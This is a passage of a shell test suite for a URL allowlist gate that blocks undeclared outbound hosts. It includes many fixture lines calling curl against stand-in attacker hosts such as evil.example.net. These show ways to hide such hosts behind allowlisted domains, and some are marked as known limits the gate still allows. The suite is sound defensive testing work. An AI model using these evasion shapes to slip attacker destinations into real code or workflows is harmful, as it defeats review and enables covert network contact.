check "ws on loopback" allow "$sample_dir/z5.rs" \
  'const W: &str = "ws://127.0.0.1:20026/v1/session/ws";'

check "leading dollar-brace host is skipped" allow "$sample_dir/z6.sh" \
  'curl -sSfL "https://${ARCHIVE_HOST}/erpc.tar.xz"'

# An inner `}` inside a `${{ }}` expression, followed by a space, with a real
# registrable domain after the closing `}}`. This is the case that makes the
# `${{` arm of awk's expression tracking a control rather than an assumption,
# and it was NOT obvious: the arm looked redundant, because `${` also starts
# with `${` and every realistic Actions expression contains no inner brace,
# so no case here distinguished the two and the mutation matrix reported the
# arm as untested.
#
# It is not redundant. Without the `${{` arm, `${` pairs with the FIRST `}`,
# the authority ends at the space that follows it, and what is left --
# `${{ a }` -- is removed entirely by strip_expressions, so the host reads as
# wholly templated and is SKIPPED. The `.evil.example.net` after the closing
# braces is never seen. Constructing this input is what turned "probably
# redundant" into "demonstrably required"; "no case fails without it" had
# already been wrong once on this branch.
check "an inner brace inside a workflow expression cannot hide a domain" block "$sample_dir/z7c.sh" \
  'curl -sSfL "https://${{ a } b }}.evil.example.net/x"'

# A SPACE inside a `${ }` expression. This is what makes awk's
# expression tracking a tested control rather than an assumption: without
# it the authority ends at the space, leaving the unbalanced `${ARCHIVE_HOST`
# to be reported for an unexpected character. Every other `${ }` fixture
# here is space-free, so none of them could tell the difference -- a shell
# default value is the ordinary way a space gets in there.
check "a space inside a dollar-brace default does not end the URL" allow "$sample_dir/z7b.sh" \
  'curl -sSfL "https://${ARCHIVE_HOST:-fallback host}/erpc.tar.xz"'

check "leading command substitution host is skipped" allow "$sample_dir/z7.sh" \
  'curl -sSfL "https://$(cat host)/erpc.tar.xz"'

check "documentation host in a .txt file" allow "$sample_dir/z8.txt" \
  'See https://semver.org for the versioning scheme.'

# An expression after an allowlisted prefix. This is the mechanism the
# backslash case covers, in its other form: the literal prefix is declared,
# the expression can be empty, and the registrable domain is the attacker's.
# The existing template cases all use evil.example.com as the PREFIX, so they
# block on the prefix alone and would pass with the suffix check removed.
check "empty template after an allowlisted prefix (typescript)" block "$sample_dir/t1.ts" \
  'const a = `https://github.com${""}.evil.example.net/x`;'

check "template after an allowlisted prefix (github actions)" block "$sample_dir/t2.yml" \
  '      - run: curl https://github.com${{ env.NOTHING }}.evil.example.net/x'

check "command substitution after an allowlisted prefix (shell)" block "$sample_dir/t3.sh" \
  'curl "https://github.com$(true).evil.example.net/x"'

check "backtick substitution after an allowlisted prefix (shell)" block "$sample_dir/t4.sh" \
  'curl "https://github.com`true`.evil.example.net/x"'

check "a second template hides the suffix too" block "$sample_dir/t5.ts" \
  'const a = `https://solana-snapshot-${a}x${b}.erpc.global`;'

check "the literal parts may not add a dot of their own" block "$sample_dir/t6.ts" \
  'const a = `https://solana-snapshot-${r}.evil.example.net.erpc.global.x`;'

# ... and the shape HOST_PATTERNS exists to permit must still pass, or the
# rule above is just a ban on templates.
check "declared host pattern with a template label" allow "$sample_dir/t7.ts" \
  'const u = `https://solana-snapshot-${region}.erpc.global`;'

check "template in the path of a declared host" allow "$sample_dir/t8.sh" \
  'curl "https://user-api.erpc.global/v1/${id}"'

# The seam. An earlier arrangement answered the allowlist question first and
# returned, so a host matching the declared pattern carried a plaintext
# scheme, a Cyrillic label or an escape past checks this gate states as
# absolute. Each of these four passed, and each is a different check.
check "plaintext http survives a pattern template" block "$sample_dir/s1.ts" \
  'const u = `http://solana-snapshot-${region}.erpc.global/x`;'

check "plaintext ws survives a pattern template" block "$sample_dir/s2.ts" \
  'const u = `ws://solana-snapshot-${region}.erpc.global/x`;'

check "homograph label beside a pattern template" block "$sample_dir/s3.ts" \
  'const u = `https://solana-snapshot-\xd0\xb0${r}.erpc.global/x`;'

check "escape sequence beside a pattern template" block "$sample_dir/s4.ts" \
  'const u = `https://solana-snapshot-\x5cx2e${r}.erpc.global/x`;'

# An expression at the START of the host. What follows it is the registrable
# domain, so "there is no literal to check" is only true when nothing
# literal follows at all.
check "expression first, attacker domain after (dollar-brace)" block "$sample_dir/e1.ts" \
  'const u = `https://${A}.evil.example.net/x`;'

check "expression first, attacker domain after (handlebars)" block "$sample_dir/e2.yml" \
  '      - run: curl https://{{ host }}.evil.example.net/x'

check "expression first, attacker domain after (command substitution)" block "$sample_dir/e3.sh" \
  'curl "https://$(h).evil.example.net/x"'

check "the same host through userinfo answers the same way" block "$sample_dir/e4.sh" \
  'curl "https://u@${A}.evil.example.net/x"'

# The dot rule, in both directions. Without it a declared pattern would
# vouch for a different registrable domain. The existing t6 case fails the
# ends-with test before the dot rule is reached, so it does not pin this.
check "a dot in the tail moves the domain" block "$sample_dir/dot1.ts" \
  'const u = `https://solana-snapshot-${r}.evil.erpc.global/x`;'

check "a dot in the head moves the domain" block "$sample_dir/dot2.ts" \
  'const u = `https://solana-snapshot-x.y${r}.erpc.global/x`;'

# The matcher must never lose a URL. An earlier version rewrote expressions
# to placeholders before scanning; `[^}]*` ran to the next closer anywhere
# on the line, so an unbalanced opener before a URL and a closer after it
# replaced the URL itself and nothing downstream ever ran. These three
# failed open and silent: no finding, exit 0.
check "an unbalanced brace before a URL must not swallow it" block "$sample_dir/w1.ts" \
  'const tpl = "use ${ph"; const b = "https://collector.evil.example.net/x"; const e = "}";'

check "an unbalanced brace in a shell line must not swallow it" block "$sample_dir/w2.sh" \
  'RUN echo "${" && curl https://evil.example.com/x && echo "}"'

check "an unbalanced paren in prose must not swallow it" block "$sample_dir/w3.md" \
  'See `$(` (and https://evil.example.com/x) for details.'

# An unterminated opener inside the host. The text after it is literal and
# is the registrable domain, so this is not the "nothing to check" case.
check "unterminated brace keeps its domain checked" block "$sample_dir/w4.ts" \
  'const u = `https://${x.evil.example.net`;'

check "unterminated paren keeps its domain checked" block "$sample_dir/w5.ts" \
  'const u = `https://$(x.evil.example.net`;'

check "unterminated handlebars keeps its domain checked" block "$sample_dir/w6.ts" \
  'const u = `https://{{x.evil.example.net`;'

# A space inside a balanced expression must not end the URL.
# Asserted on the MESSAGE: with the balanced branch removed the host becomes
# `{{`, which is not allowlisted either, so a block proves nothing. Only the
# whole-authority read produces "expression in host".
check_msg "a space inside handlebars does not end the URL" "$sample_dir/w7.yml" \
  '      - run: curl https://{{ host }}.evil.example.net/x' \
  'expression in host'

check "a declared host survives a space inside an expression" allow "$sample_dir/w8.yml" \
  '      - run: curl -sSfL "https://${{ env.X }}@user-api.erpc.global/v1"'

# A backtick is also a string quote, so a declared host written in a
# template literal must not be mistaken for an expression host.
check "a declared host in a template literal is not an expression" allow "$sample_dir/w9.ts" \
  'const u = `https://user-api.erpc.global`;'

# NO LONGER A LIMIT. Described when it was closed as the last silent pass in
# check_occurrence, which it was not: the same backtick with a declared host
# in front of it was found a round later, and is pinned with the shell
# concatenation cases below. This was
# `allow` while the authority ended at the space inside the backtick
# expression, leaving `\x60cat` -- whose mid-punctuation prefix is EMPTY, so
# the function fell through to the non-empty test and RETURNED SUCCESS with
# the real domain after the space still unexamined. In a workflow `run:`
# step the backtick is a command substitution and that domain is contacted.
#
# The fix is not to widen the backtick rule, which is what the old comment
# here ruled out and was right to: pairing backticks across a space would
# swallow `\x60https://semver.org\x60.` and
# `\x60https://user-api.erpc.global\x60.trim()` to end of line, both correct
# lines. It is to report when the prefix is empty, because an authority that
# begins with punctuation has no literal part to judge -- so the honest
# answer is neither to resolve it nor to skip it.
#
# check_msg writes its fixture with %s, not %b, so the backticks here are
# literal rather than \x60 escapes. A `check` case next to this one may
# still use the escapes; the two helpers differ in that one respect.
#
# The report names `cat` rather than the domain, which is all the gate can
# honestly say: the domain is past a terminator and was never part of this
# authority.
check_msg "a backtick expression with a space is reported" "$sample_dir/w10.sh" \
  'curl https://`cat host`.evil.example.net/x' \
  'the authority begins with punctuation'

# The two directions the predicate has to separate, both new here.
check "a backtick followed by another domain is reported" block "$sample_dir/w11.ts" \
  'const a = "https://github.com\x60;evil.example.net/x";'

check "a declared host in a code span ending a sentence is fine" allow "$sample_dir/w12.md" \
  'See \x60https://semver.org\x60. It is the spec.'

check "a declared host followed by a method call is fine" allow "$sample_dir/w13.ts" \
  'const u = \x60https://user-api.erpc.global\x60.trim();'

# The authority has three parts and check_url discards two of them to reach
# the host. Each discard is where the matcher and check_url can disagree,
# and twice a tightening of the matcher broke one without anyone noticing.
# One case per part, in both directions.

# userinfo. A colon is legal there, so a matcher that cannot cross one cuts
# before the @ and reads the userinfo as the host.
check "a password in userinfo does not become the host" block "$sample_dir/a1.sh" \
  'curl "https://github.com:x@evil.example.net/x"'

check "userinfo before a declared host is fine" allow "$sample_dir/a2.sh" \
  'curl "https://u:p@user-api.erpc.global/v1"'

check "an expression in userinfo does not hide the host" block "$sample_dir/a3.yml" \
  '      - run: curl "https://${{ env.X }}@evil.example.net/v1"'

# TWO @ signs. Every URL parser splits the authority at the LAST one, and
# What these cases pin is the USERINFO BRANCH OF `url_re`, not the
# `${hostport##*@}` derivation that the same rule is written to. Reverting
# that derivation to `${hostport#*@}` leaves all 150 cases passing, because
# with two or more `@` the first-`@` host still CONTAINS an `@`, and the
# character check reports it with a different message. That makes the
# derivation defensive redundancy rather than an untested hole -- but it is
# not what these four assert, and the comment used to say it was.
# A grammar that stopped at
# the first @ handed over the middle component -- a declared host vouching
# for a destination that is not it.
# These assert the HOST NAMED, not the exit code, and one of each pair is
# prose. Both were .sh asserting `block` only, and in a code file the
# boundary guard that used to live here reported them for a different
# reason -- so they passed with the userinfo rule reverted to stopping at
# the first @, which is the defect they exist for. Prose never had that
# second control, and check_msg pins which host the gate resolved.
check_msg "a declared host between two @ signs does not vouch" "$sample_dir/a7.sh" \
  'curl "https://a@user-api.erpc.global@evil.example.net/x"' \
  'https://evil.example.net'

check_msg "the same shape in prose names the real host too" "$sample_dir/a7b.md" \
  'Run `curl "https://a@user-api.erpc.global@evil.example.net/x"` to fetch it.' \
  'https://evil.example.net'

check_msg "a password before two @ signs does not vouch either" "$sample_dir/a8.sh" \
  'curl "https://u:p@user-api.erpc.global@evil.example.net/x"' \
  'https://evil.example.net'

check_msg "a password before two @ signs, in prose" "$sample_dir/a8b.md" \
  'See https://u:p@user-api.erpc.global@evil.example.net/x for the form.' \
  'https://evil.example.net'

# NO LONGER A LIMIT. This was `allow` under the previous design, where the
# match ended at the first colon and so judged the part before it: the gate
# stated that as a limit and argued it was acceptable because no URL parser
# accepts a non-numeric port. The inverted scanner does not end an authority
# at a colon, so it sees the whole thing and asks whether what follows the
# colon is a port. Here it is not, and the line is reported. One of the two
# limits this rewrite removed outright rather than restating.
check_msg "a colon that is not a port is reported" "$sample_dir/a9.sh" \
  'curl "https://user-api.erpc.global:x.evil.example.net/y"' \
  'is followed by something that is not a port'

# The false positives that limit buys back. Each is a correct line.
check "a bare scheme is not a truncated authority" allow "$sample_dir/a10.rs" \
  'let rest = url.strip_prefix("https://")?;'

check "a declared host followed by a colon in code" allow "$sample_dir/a11.sh" \
  '# See https://erpc.global: the project home page'

check "a declared host followed by a colon in prose" allow "$sample_dir/a12.md" \
  'See [ERPC](https://erpc.global): the multi-chain endpoint.'

check "a templated port on the loopback callback" allow "$sample_dir/a13.sh" \
  'curl "http://127.0.0.1:${PORT}/callback"'

check "a templated port on a declared host" allow "$sample_dir/a14.rs" \
  'let u = format!("https://user-api.erpc.global:{port}/v1");'

# IP-literal. The brackets are terminal: anything after the ] is a new
# token, never part of this host.
check "a bracketed host does not absorb the next scheme" block "$sample_dir/a4.sh" \
  'curl "https://[::1]https://evil.example.net/x"'

check "a bracketed loopback with a port is fine" allow "$sample_dir/a5.ts" \
  'let u = "https://[::1]:8899/rpc";'

# port. Only a trailing run of digits is one. A colon inside an expression
# is not, and cutting there used to mangle a declared pattern host.
check "a colon inside an expression is not a port" allow "$sample_dir/a6.sh" \
  'curl "https://solana-snapshot-${a:-b}.erpc.global/x"'

# The characters the host is trimmed at, INSIDE a host rather than between
# two URLs. All three resolve under node's `new URL()` -- hostname
# api.github.com,evil.example.net and so on, served by a wildcard record
# under evil.example.net -- and all three were silent while the tail test
# fired on a backtick only.
check_msg "a comma inside the host does not hide the rest" "$sample_dir/c1.rs" \
  'let u = "https://api.github.com,evil.example.net/x";' \
  'punctuation inside the host hides the rest of it'

check_msg "a semicolon inside the host does not either" "$sample_dir/c2.rs" \
  'let u = "https://api.github.com;evil.example.net/x";' \
  'punctuation inside the host hides the rest of it'

check_msg "a closing paren inside the host does not either" "$sample_dir/c3.rs" \
  'let u = "https://api.github.com)evil.example.net/x";' \
  'punctuation inside the host hides the rest of it'

# ...and the correct lines that the same characters appear on, which is why
# the test is on the TAIL and not on the character. Each of these is a
# declared host followed by ordinary punctuation.
check "a declared host closing a markdown link" allow "$sample_dir/c4.md" \
  'See [ERPC](https://erpc.global): the multi-chain endpoint.'

check "a declared host before a comma in prose" allow "$sample_dir/c5.md" \
  'Use https://erpc.global, then sign in.'

check "a declared host before a semicolon in code" allow "$sample_dir/c6.ts" \
  'const h = "https://user-api.erpc.global";'

check "a backtick-quoted declared host with a method call" allow "$sample_dir/c7.ts" \
  'const h = `https://user-api.erpc.global`.trim();'

check "a JSON array of two declared hosts" allow "$sample_dir/c8.json" \
  '{"u": ["https://erpc.global","https://github.com"]}'

# TWO DECLARED HOSTS IN A COMMA-SEPARATED LIST, with no space. This is what
# makes the separator split in normalise() a tested control. The split is
# not needed for blocking power -- awk finds the second scheme occurrence
# either way, because a comma is a word boundary -- so the mutation matrix
# reported it as catching nothing, and no case here distinguished the two
# designs. It earns its place on the other two counts, which this case and
# the four invariant cases above together pin:
#
#   * without it this correct line is REPORTED. The first occurrence's
#     authority runs to the second scheme's colon, `erpc.global,https`, and
#     the tail test sees a trailing scheme word. With the split the line is
#     two URLs, both declared, and allowed.
#   * with it, the separator shapes name `two.evil.example.net` -- the host
#     that would actually be contacted -- instead of a merged authority.
check "two declared hosts separated by a comma" allow "$sample_dir/c9.sh" \
  'curl https://erpc.global,https://github.com'

# The slash-collapse rule is anchored on the left. Without that anchor the
# scheme alternation matched the TAIL of any word, so `flows:`, `rows:` and
# `Windows:` became a synthetic `ws://` and the gate reported ordinary Rust,
# TypeScript and prose. The tree passed only because its one near-miss,
# `Workflows:` in an agent definition, happens to have a space after the
# colon. `xhttps:` is correctly left alone: that scheme is not special, so no
# parser applies the slash-skipping rule to it.
check "a bolded Windows heading in prose" allow "$sample_dir/n1.md" \
  '**Windows:** download the installer from the release.'

check "a table cell ending in a scheme word" allow "$sample_dir/n2.md" \
  '| Windows:|yes|'

check "a scheme word followed by text in prose" allow "$sample_dir/n3.md" \
  'Supported: Linux, macOS, Windows:x86_64 and more.'

check "a scheme word followed by a bracket" allow "$sample_dir/n4.md" \
  'Known workflows:[ci] and [release] run on push.'

check "a rust binding whose name ends in a scheme" allow "$sample_dir/n5.rs" \
  'let flows:u32 = 1;'

check "a typescript binding ending in a scheme" allow "$sample_dir/n6.ts" \
  'const rows:Array<T> = [];'

check "a shell string whose word ends in a scheme" allow "$sample_dir/n7.sh" \
  'echo "shows:$x"'

# ONE CASE PER ENTRY in the two character lists the gate's own header offers
# as the bounded cost of the default-report design. That claim was checked by
# dropping entries one at a time, and most of them had no case: the lists
# were doing real work on inputs nothing exercised, so a future refactor
# could have dropped an entry and produced false positives that are loud to
# users and silent to CI. These are the correct lines each entry keeps
# working. Every one of them is `allow`.
#
# authority_end / TERM -- where an authority stops.
check "a query string ends the authority" allow "$sample_dir/t1.md" \
  'See https://erpc.global?region=ams for it.'

check "a fragment ends the authority" allow "$sample_dir/t2.md" \
  'See https://semver.org#spec for the grammar.'

check "a single quote ends the authority" allow "$sample_dir/t3.ts" \
  "let u = 'https://erpc.global';"

check "an angle bracket ends the authority" allow "$sample_dir/t4b.md" \
  'Autolink: <https://semver.org> in markdown.'

check "an opening angle bracket after a host" allow "$sample_dir/t5.md" \
  'See https://erpc.global<br> here.'

# authority_tail_punct -- what is stripped from the end.
check "a closing bracket is stripped from the end" allow "$sample_dir/t6.toml" \
  'urls = [https://erpc.global]'

check "an exclamation mark is stripped from the end" allow "$sample_dir/t7.md" \
  'Use https://erpc.global!'

check "a closing brace is stripped from the end" allow "$sample_dir/t8.yml" \
  'opts: {url: https://erpc.global}'

# --- shell string concatenation next to a URL --------------------------------
#
# In a shell word, quoted and unquoted parts and substitutions are JOINED. So
# a quote or backtick that ends the authority does not end the host the shell
# builds, and the allowlist was asked about the declared prefix alone:
#
#   $ bash -c 'echo "https://erpc.global`echo .evil.example.net`/p"'
#   https://erpc.global.evil.example.net/p
#
# Closing this class completely needs a model of how the shell builds a word,
# which is a parser written in a text matcher -- the machinery this gate has
# deleted twice. So it is closed where the shape is unambiguous and stated as
# a limit where it is not. Both halves are pinned below, so that a change
# which closes a limit, or reopens a closed one, has to update a case here.
#
# CLOSED: a backtick inside the host followed by a letter or digit is the
# start of a command name, not the end of a quote. The truncated prefix used
# to answer the allowlist alone and every one of these was allowed in
# silence, including through a declared HOST_PATTERNS pair.
check_msg "a backtick then a command after a declared host" "$sample_dir/sc1.sh" \
  'curl https://erpc.global`echo .evil.example.net`/p' \
  'a backtick inside the host starts a command'

check_msg "a backtick then a command after a declared pattern" "$sample_dir/sc2.sh" \
  'curl https://solana-snapshot-x.erpc.global`cat y`/p' \
  'a backtick inside the host starts a command'

check_msg "a backtick then a command in a workflow step" "$sample_dir/sc3.yml" \
  '      - run: curl https://erpc.global`echo .evil.example.net`/p' \
  'a backtick inside the host starts a command'

check_msg "a backtick then a command after userinfo" "$sample_dir/sc4.sh" \
  'curl https://u@erpc.global`echo .evil.example.net`/p' \
  'a backtick inside the host starts a command'

# CLOSED: a quote that ends the host, followed at once by `$` or a backtick.
# Nothing but an interpolation begins that way, and in the other languages
# here the shape is a syntax error rather than a correct line.
check_msg "a closing quote then a command substitution" "$sample_dir/sc5.sh" \
  'curl "https://erpc.global"$(cat f)/p' \
  'a quote ends the host and the shell would join what follows it'

check_msg "a closing quote then a parameter expansion" "$sample_dir/sc6.sh" \
  'curl "https://erpc.global"${X}/p' \
  'a quote ends the host and the shell would join what follows it'

check_msg "a closing single quote then a variable" "$sample_dir/sc7.sh" \
  "curl 'https://erpc.global'\$X/p" \
  'a quote ends the host and the shell would join what follows it'

check_msg "a closing quote then a backtick" "$sample_dir/sc8.sh" \
  'curl "https://erpc.global"`cat f`"/p"' \
  'a quote ends the host and the shell would join what follows it'

# ...and the correct lines that share the shape. The quote rule must not touch
# a method call on a string literal, and the backtick rule must not touch a
# backtick that closes a quote and is followed by punctuation.
check "a method call on a string literal in rust" allow "$sample_dir/sc9.rs" \
  'let u = "https://erpc.global".to_string();'

check "a declared host closing an inline code span" allow "$sample_dir/sc10.md" \
  'Run `curl https://erpc.global` now.'

check "a quoted URL followed by a path" allow "$sample_dir/sc11.sh" \
  'curl "https://erpc.global"/v1'

# KNOWN LIMITS. Allowed today, and each one is a live destination when a
# shell runs it. They are pinned as `allow` so that they are a decision and
# not a surprise; a change that closes one should flip its case, not delete
# it. All three are stated in the header and in docs/public-hosts.md.
#
# A backtick right after the host, then a SPACE. Indistinguishable, short of
# parsing shell quoting, from a backtick closing an inline code span before
# the next word -- which is the correct line just above.
check "KNOWN LIMIT: a backtick then a space after a declared host" allow "$sample_dir/sk1.sh" \
  'curl https://erpc.global` cat f`/p'

# A quote that ends the host, then a DOT. In shell that joins the words; in
# Rust, TypeScript and Python it is a method or property access, as in the
# `.to_string()` case above, and the two cannot be told apart from the text.
check "KNOWN LIMIT: a closing quote then a dot" allow "$sample_dir/sk2.sh" \
  "curl 'https://api.github.com'.evil.example.net/x"

# A quote that ends the host, then a LETTER -- whether the quote closes a
# string the shell then concatenates, or sits inside the host as the URL
# Standard permits. Reporting it would also report a possessive in prose,
# `https://erpc.global's page`.
check "KNOWN LIMIT: a closing quote then a letter" allow "$sample_dir/sk3.sh" \
  'curl "https://erpc.global"evil.example.net/x'

check "KNOWN LIMIT: a quote inside the host" allow "$sample_dir/sk4.sh" \
  "curl https://api.github.com'evil.example.net/x"

# A URL split across two lines by a multi-line string literal. The Standard
# deletes LF as it deletes tab and CR, so the two lines are one host to a
# parser; this gate reads one line at a time and sees a declared host on the
# first and no scheme on the second. `check` writes with %b, so the \n here
# is a real line break in the fixture.
check "KNOWN LIMIT: a URL split across two lines" allow "$sample_dir/sk5.rs" \
  'let u = "https://api.github.com\n.evil.example.net/x";'

# CLOSED: a quote right after the scheme. awk stops the authority at the
# quote and hands over an EMPTY one, which used to return success before the
# terminator was looked at. The shell joins the quoted part on, so these are
# plain destinations needing no declared host at all:
#
#   $ bash -c 'echo https://"evil.example.net"/x'
#   https://evil.example.net/x
check_msg "a quoted host right after the scheme" "$sample_dir/sq1.sh" \
  'curl https://"evil.example.net"/x' \
  'a quote follows the scheme, so the host is outside the literal'

check_msg "a single-quoted host right after the scheme" "$sample_dir/sq2.sh" \
  "curl https://'evil.example.net'/x" \
  'a quote follows the scheme, so the host is outside the literal'

check_msg "a quoted host after userinfo naming a declared host" "$sample_dir/sq3.sh" \
  'curl https://erpc.global@"evil.example.net"/x' \
  'a quote follows the scheme, so the host is outside the literal'

check_msg "an interpolation in quotes right after the scheme" "$sample_dir/sq4.sh" \
  'curl "https://"$(cat f).evil.example.net/x' \
  'a quote follows the scheme, so the host is outside the literal'

check_msg "a quoted host in a workflow step" "$sample_dir/sq5.yml" \
  '      - run: curl https://"evil.example.net"/x' \
  'a quote follows the scheme, so the host is outside the literal'

# The same, reached by the second empty return: the trailing-punctuation
# strip removes the `}` and leaves nothing. node accepts the host
# `}evil.example.net`.
check_msg "a quoted host after stripped punctuation" "$sample_dir/sq6.sh" \
  'curl https://}"evil.example.net"/x' \
  'a quote follows the scheme, so the host is outside the literal'

# CLOSED: a quote ending a declared host, followed by a character the shell
# joins on and that no other language here accepts in that position. `@`
# REPLACES the host -- node resolves https://erpc.global@evil.example.net/x
# to evil.example.net -- `{` is brace expansion, and the rest extend it.
check_msg "a closing quote then an at sign" "$sample_dir/sq7.sh" \
  'curl "https://erpc.global"@evil.example.net/x' \
  'a quote ends the host and the shell would join what follows it'

check_msg "a closing quote then the same quote again" "$sample_dir/sq8.sh" \
  'curl "https://erpc.global"".evil.example.net/x' \
  'a quote ends the host and the shell would join what follows it'

check_msg "a closing quote then a brace expansion" "$sample_dir/sq9.sh" \
  'curl "https://erpc.global"{.evil.example.net,}/x' \
  'a quote ends the host and the shell would join what follows it'

check_msg "a closing quote then a digit" "$sample_dir/sq10.sh" \
  'curl "https://erpc.global"8.evil.example.net/x' \
  'a quote ends the host and the shell would join what follows it'

check_msg "a closing quote then an underscore" "$sample_dir/sq11.sh" \
  'curl "https://erpc.global"_x.evil.example.net/x' \
  'a quote ends the host and the shell would join what follows it'

# ...and the correct lines the two closes must not touch. Building a URL
# from a runtime host with nothing literal in it is the wholly-templated
# case the header states; a nested quote is how a jq filter or a grep
# pattern quotes a JSON string inside a shell argument.
check "a scheme constant with a method call" allow "$sample_dir/sq12.rs" \
  'let n = "https://".len();'

check "a scheme concatenated with a runtime host" allow "$sample_dir/sq13.ts" \
  "let u = 'https://' + host;"

check "a JSON string quoted inside a shell argument" allow "$sample_dir/sq14.sh" \
  "jq '.url == \"https://erpc.global\"' f.json"

# KNOWN LIMITS that are the complement of the closed set. The header states
# the open part as everything NOT in that set, so the list cannot leave a
# shape out; these pin representative members of it, one per kind.
check "KNOWN LIMIT: a backtick after a declared host, then a slash" allow "$sample_dir/sk6.sh" \
  'curl https://erpc.global`/bin/echo .evil.example.net`/p'

check "KNOWN LIMIT: a backtick as the last character of the authority" allow "$sample_dir/sk7.sh" \
  'curl https://erpc.global`'

check "KNOWN LIMIT: a closing quote then a comma" allow "$sample_dir/sk8.sh" \
  'curl "https://erpc.global",evil.example.net/x'

check "KNOWN LIMIT: a closing quote then the other quote" allow "$sample_dir/sk9.sh" \
  "curl \"https://erpc.global\"'.evil.example.net/x'"

check "KNOWN LIMIT: a closing quote then a hyphen" allow "$sample_dir/sk10.sh" \
  'curl "https://erpc.global"-evil.example.net/x'

# The same open shape reached through the port rule: the port and the comma
# end the literal host, and a quote then a letter follows, which is the
# first open item in the header. main reported it for the colon instead;
# without the port (`https://erpc.global,"x"@evil...`) main allows it too, so
# the port rule adds no destination the gate did not already pass.
check "KNOWN LIMIT: a port, a comma, then a quoted word and an at sign" allow "$sample_dir/sk11.sh" \
  'curl https://erpc.global:8080,"x"@evil.example.net/p'

check "KNOWN LIMIT: a comma, then a quoted word and an at sign, no port" allow "$sample_dir/sk12.sh" \
  'curl https://erpc.global,"x"@evil.example.net/p'

# --- the invariant ------------------------------------------------------
#
# Every shape-specific case above pins one bypass. This pins the property
# they all violated: a line holding N URLs must yield N findings' worth of
# scrutiny, never fewer. Three rounds running, the defect was that one match
# absorbed a second URL and `grep -o` then never emitted it -- the gate saw
# one host, approved it, and the absorbed destination was never evaluated.
#
# The check is on the GATE's output, not the matcher's, and it asserts that
# EACH host is named by its own distinct marker domain. Counting lines that
# mention a shared domain was not enough: a report about a merged host
# interpolates that host, so the finding that proves the bug would satisfy
# the count. Distinct markers cannot be satisfied that way.
#
# The assertion is that each marker appears SOMEWHERE in the output, not
# that each is the host of its own finding. One report cannot name both
# today, because that host would need a :// inside it and the grammar
# forbids one -- but if a message is ever widened to quote surrounding
# text, tighten this to match the host field of each finding.
invariant() {
  local name="$1" content="$2"; shift 2
  local rel="$sample_dir/inv.sh" abs="$repo_root/$sample_dir/inv.sh"
  mkdir -p "$(dirname "$abs")"
  printf '%s\n' "$content" > "$abs"
  local out missing="" m
  out="$("$sh" "$gate" "$rel" 2>&1)"
  rm -f "$abs"; rmdir -p "$(dirname "$abs")" 2>/dev/null || true
  for m in "$@"; do
    case "$out" in *"$m"*) ;; *) missing="$missing $m";; esac
  done
  if [ -z "$missing" ]; then
    pass=$((pass + 1)); printf 'ok   %s\n' "$name"
  else
    fail=$((fail + 1))
    printf 'FAIL %s (never named:%s)\n%s\n' "$name" "$missing" "$out"
  fi
}

invariant "a second URL inside a command substitution is still judged" \
  'curl "https://one.evil.example.net/x$(echo https://two.evil.example.net/y)"' \
  one.evil.example.net two.evil.example.net

invariant "a second URL inside handlebars is still judged" \
  'a https://one.evil.example.net/x {{ y https://two.evil.example.net/z }} b' \
  one.evil.example.net two.evil.example.net

invariant "a second URL spliced across two string literals is still judged" \
  'const a = "https://one.evil.example.net/${x"; const b = "https://two.evil.example.net/y}";' \
  one.evil.example.net two.evil.example.net

invariant "a second URL inside a GitHub Actions expression is still judged" \
  'a https://one.evil.example.net/x ${{ y https://two.evil.example.net/z }} b' \
  one.evil.example.net two.evil.example.net

invariant "nested command substitutions do not hide a URL" \
  'curl "https://one.evil.example.net/$(a $(b https://two.evil.example.net/y))"' \
  one.evil.example.net two.evil.example.net

invariant "a second scheme in the port position is still judged" \
  'curl https://one.evil.example.net:https://two.evil.example.net/x' \
  one.evil.example.net two.evil.example.net

# THE FIRST HOST IS DECLARED. Every case in this block used to put an
# undeclared host first, which means the line was reported whatever became
# of the second URL -- so none of them could fail for the class of defect
# below, and the header's claim that "the suite asserts that directly" was
# false as written. A declared first host produces no finding of its own,
# so the only thing that can name the second URL is the second URL being
# evaluated.
#
# Each of these was silent, exit 0, no output, before normalise() learned to
# separate a `)`, `,`, `;` or backtick from a following scheme: the match ran
# to the second scheme's colon, the trim reduced it to the declared host, and
# `grep -o` resumed PAST the second scheme, so that URL was never emitted.
invariant "a comma after a declared host does not swallow the next URL" \
  'curl https://erpc.global,https://two.evil.example.net/x' \
  'two.evil.example.net'

invariant "a semicolon after a declared host does not either" \
  'curl https://erpc.global;https://two.evil.example.net/x' \
  'two.evil.example.net'

invariant "a closing paren after a declared host does not either" \
  'curl "(https://erpc.global)https://two.evil.example.net/x"' \
  'two.evil.example.net'

invariant "a backtick after a declared host does not either" \
  'const a = `https://erpc.global`https://two.evil.example.net/x;' \
  'two.evil.example.net'

# ...and the same with no slashes on the second URL, which is why the split
# runs after the slash collapse rather than before it.
invariant "a comma then a slashless second URL is still judged" \
  'curl https://erpc.global,https:two.evil.example.net/x' \
  'two.evil.example.net'

# THE SPLIT'S OWN BOUNDARY. The separator split only fires when one of
# `)`, `,`, `;` or a backtick sits IMMEDIATELY before a scheme. Put any one
# character the host class admits in between and it does not fire: the match
# runs to the second scheme's colon again and the tail is `xhttps`, which
# carries no dotted pair. Every one of these was silent at c1c4a54 -- the
# round-11 defect, one character away from the round-11 fix -- and the
# trailing-scheme-word arm of the tail test is what catches them. It had been
# deleted as redundant on a measurement that no case could contradict.
invariant "a letter between a comma and the next scheme" \
  'curl https://erpc.global,xhttps://two.evil.example.net/x' \
  'erpc.global,xhttps'

invariant "a letter between a semicolon and the next scheme" \
  'curl https://erpc.global;ahttps://two.evil.example.net/x' \
  'erpc.global;ahttps'

invariant "a letter between a paren and the next scheme" \
  'curl "(https://erpc.global)qhttps://two.evil.example.net/x"' \
  'erpc.global)qhttps'

invariant "punctuation between a comma and the next scheme" \
  'curl https://erpc.global,_.https://two.evil.example.net/x' \
  'erpc.global,_.https'

invariant "a scheme-like word before the next scheme" \
  'curl https://erpc.global,wshttps://two.evil.example.net/x' \
  'erpc.global,wshttps'

invariant "a digit between a comma and the next scheme" \
  'curl https://erpc.global,0https://two.evil.example.net/x' \
  'erpc.global,0https'

invariant "two plain URLs on one line are both named" \
  'const a = "https://one.evil.example.net/1"; const b = "https://two.evil.example.net/2";' \
  one.evil.example.net two.evil.example.net

# --- the gate must fail CLOSED ---------------------------------------------
#
# The scan runs in a process substitution, so an exit status does not reach
# the gate's own on its own account. A stage that cannot run therefore
# produced zero records: no findings, exit 0, every URL in the tree allowed.
# That is the one failure mode where a gate must not be quiet.
#
# The scan pipeline is `cat | tr | sed | awk`, and each of cat, sed and awk is
